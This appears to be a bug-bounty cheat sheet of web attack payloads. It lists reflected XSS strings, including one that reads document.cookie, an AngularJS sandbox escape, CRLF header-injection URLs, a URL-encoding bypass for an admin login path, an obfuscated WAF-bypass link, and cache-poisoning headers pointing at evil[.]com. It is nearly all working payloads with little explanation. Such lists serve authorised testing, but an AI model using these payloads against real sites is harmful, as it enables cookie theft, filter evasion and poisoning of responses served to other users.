# Cross-Site Scripting (XSS)
1. [Finding XSS using Web Archive](https://github.com/djmahe4/bug-bounty/blob/main/XSS/Wayback.md)
## Reflected XSS
1. ```https://www.target.net/inc.search_ney.php```>```<script>alert()</script>```,```<img src=x onerror=alert()>```,```<svg onload=alert()>``` >[link](https://medium.com/@osamaashraf1233/reflected-cross-site-scripting-in-search-functionality-d584593b966f)
2. `">>>>>><marquee>RXSS</marquee></head><abc></script><script>alert(document.cookie)</script><meta`
3. Angular JS: `{{$on.constructor('alert(document.domain)')()}}`
4. Custom url payload: `api/v1/db/auth/password/reset:USER_TOKEN_ID`

## CRLF

1. `/%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E
/%3f%0D%0ALocation://x:1%0D%0AContent-Type:text/html%0D%0AX-XSS-Protection%3a0%0D%0A%0D%0A%3Cscript%3Ealert(document.domain)%3C/script%3E`
## improper input validation on url

`/admin_users/sign_in` ❌<br>
`/%61dmin_users/sign_in` ✅

## WAF bypass
`<a%20href%3d'%0Dj%26%2365%3bvas%0Ac%26%23x52%3bipt%0A%0D:alert%2F%2F%8b%26%23x2029%3B%28origin%29'/>Click on Me`
[source](https://x.com/Zerodaylabowner/status/2128744472418640170)

## Cache poisoning 

Inject a header the cache doesn't key on but the app uses:
```
X-Forwarded-Host: evil[.]com
X-Forwarded-Scheme: http
```
If the response is cached with your injected content, every user who hits that cache gets your payload.<br>
[source](https://x.com/gustavorobertux/status/2123416006169346409?a=TwIi_nnoPoUQe1zsgFQ&s=19)


## Payloads
- **[XSS Now website](https://xssnow.in/)**
